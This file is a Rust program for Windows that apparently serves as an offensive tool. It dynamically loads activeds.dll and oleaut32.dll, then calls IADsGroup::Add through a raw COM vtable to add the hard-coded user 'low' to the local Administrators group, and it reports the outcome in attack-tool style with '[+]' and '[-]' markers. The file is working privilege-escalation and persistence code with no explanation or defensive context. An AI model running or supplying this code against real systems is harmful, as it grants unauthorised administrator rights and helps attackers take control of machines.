use std::ffi::OsStr;
use std::iter::once;
use std::os::windows::ffi::OsStrExt;

use windows_sys::Win32::Foundation::{E_NOINTERFACE, GetLastError, S_OK, FreeLibrary};
use windows_sys::Win32::System::Com::{CoInitializeEx, CoUninitialize, COINIT_APARTMENTTHREADED};
use windows_sys::Win32::System::LibraryLoader::{GetProcAddress, LoadLibraryW};

// IADsGroup vtable layout (0-based slots):
//   IUnknown  : [0] QueryInterface  [1] AddRef  [2] Release
//   IDispatch : [3] GetTypeInfoCount  [4] GetTypeInfo  [5] GetIDsOfNames  [6] Invoke
//   IADs      : [7] get_Name  [8] get_Class  [9] get_GUID  [10] get_ADsPath
//               [11] get_Parent  [12] get_Schema  [13] GetInfo  [14] SetInfo
//               [15] Get  [16] Put  [17] GetEx  [18] PutEx  [19] GetInfoEx
//   IADsGroup : [20] get_Description  [21] put_Description  [22] Members
//               [23] IsMember  [24] Add  [25] Remove
const SLOT_RELEASE: usize = 2;
const SLOT_ADD:     usize = 24;

type AdsFn     = unsafe extern "system" fn(*const u16, *const windows_sys::core::GUID, *mut *mut std::ffi::c_void) -> i32;
type AddFn     = unsafe extern "system" fn(*mut std::ffi::c_void, *const u16) -> i32;
type ReleaseFn = unsafe extern "system" fn(*mut std::ffi::c_void) -> u32;
type SysAllocFn = unsafe extern "system" fn(*const u16) -> *mut u16;
type SysFreeFn  = unsafe extern "system" fn(*mut u16);

fn to_wide(s: &str) -> Vec<u16> {
    OsStr::new(s).encode_wide().chain(once(0)).collect()
}

fn main() {
    let username   = "low";
    let hostname   = "dev";  // must be the machine's NetBIOS name
    let group_path = format!("WinNT://{hostname}/Administrators,group");
    let user_path  = format!("WinNT://{hostname}/{username},user");

    let result = add_via_adsi(&group_path, &user_path);
    unsafe { CoUninitialize() };

    match result {
        Ok(())    => println!("[+] '{}' added to Administrators via ADSI.", username),
        Err(hr)   => eprintln!("[-] HRESULT: 0x{:08X}", hr),
    }
}

fn add_via_adsi(group_path: &str, user_path: &str) -> Result<(), i32> {
    let hr = unsafe { CoInitializeEx(std::ptr::null(), COINIT_APARTMENTTHREADED as u32) };
    if hr < 0 { return Err(hr); }

    let hads = unsafe { LoadLibraryW(to_wide("activeds.dll").as_ptr()) };
    if hads.is_null() { return Err(unsafe { GetLastError() } as i32); }

    let ads_get_object: AdsFn = match unsafe { GetProcAddress(hads, b"ADsGetObject\0".as_ptr()) } {
        Some(f) => unsafe { std::mem::transmute(f) },
        None    => { unsafe { FreeLibrary(hads) }; return Err(E_NOINTERFACE); }
    };

    // IID_IADsGroup = {27636B00-410F-11CF-B1FF-02608C9E7553}
    let iid = windows_sys::core::GUID {
        data1: 0x27636B00, data2: 0x410F, data3: 0x11CF,
        data4: [0xB1, 0xFF, 0x02, 0x60, 0x8C, 0x9E, 0x75, 0x53],
    };

    let mut group_ptr: *mut std::ffi::c_void = std::ptr::null_mut();
    let hr = unsafe { ads_get_object(to_wide(group_path).as_ptr(), &iid, &mut group_ptr) };
    if hr < 0 { unsafe { FreeLibrary(hads) }; return Err(hr); }

    // Build a proper BSTR for the user path via SysAllocString.
    let user_wide = to_wide(user_path);
    let hole = unsafe { LoadLibraryW(to_wide("oleaut32.dll").as_ptr()) };
    let bstr_ptr: *mut u16 = if hole != std::ptr::null_mut() {
        match unsafe { GetProcAddress(hole, b"SysAllocString\0".as_ptr()) } {
            Some(f) => { let alloc: SysAllocFn = unsafe { std::mem::transmute(f) };
                         let p = unsafe { alloc(user_wide.as_ptr()) };
                         if p.is_null() { user_wide.as_ptr() as *mut u16 } else { p } }
            None => user_wide.as_ptr() as *mut u16,
        }
    } else { user_wide.as_ptr() as *mut u16 };

    let vtable = group_ptr as *mut *mut *mut usize;
    let add_fn: AddFn = unsafe { std::mem::transmute(*(*vtable).add(SLOT_ADD)) };
    let hr_add = unsafe { add_fn(group_ptr, bstr_ptr) };

    if hole != std::ptr::null_mut() {
        if bstr_ptr != user_wide.as_ptr() as *mut u16 {
            if let Some(f) = unsafe { GetProcAddress(hole, b"SysFreeString\0".as_ptr()) } {
                let free: SysFreeFn = unsafe { std::mem::transmute(f) };
                unsafe { free(bstr_ptr) };
            }
        }
        unsafe { FreeLibrary(hole) };
    }

    let release: ReleaseFn = unsafe { std::mem::transmute(*(*vtable).add(SLOT_RELEASE)) };
    unsafe { release(group_ptr); FreeLibrary(hads) };

    if hr_add == S_OK || hr_add == 0 { Ok(()) } else { Err(hr_add) }
}